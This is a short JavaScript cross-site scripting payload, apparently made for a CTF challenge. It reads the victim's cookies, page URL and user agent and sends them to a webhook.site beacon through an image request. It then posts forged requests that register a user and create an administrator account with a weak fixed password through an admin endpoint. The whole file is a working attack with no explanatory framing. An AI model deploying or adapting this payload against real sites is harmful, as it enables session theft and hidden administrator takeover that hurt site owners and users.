(function () {
  var beacon = 'https://webhook.site/37164520-d3aa-4684-b40b-5d5e62f041ab';
  var q = '?c=' + encodeURIComponent(document.cookie) +
          '&l=' + encodeURIComponent(location.href) +
          '&u=' + encodeURIComponent(navigator.userAgent) +
          '&t=' + Date.now();
  new Image().src = beacon + q;
  $.post('/Home/Index/register', {
    name: 'ctfxss1205',
    pwd: '123456',
    other: 'xss-marker'
  });
  $.post('/Admin/Admin/add', {
    username: 'ctfq',
    password: '123456',
    password_confirm: '123456',
    usertype: 1,
    status: 1,
    submit: '提交'
  });
})();
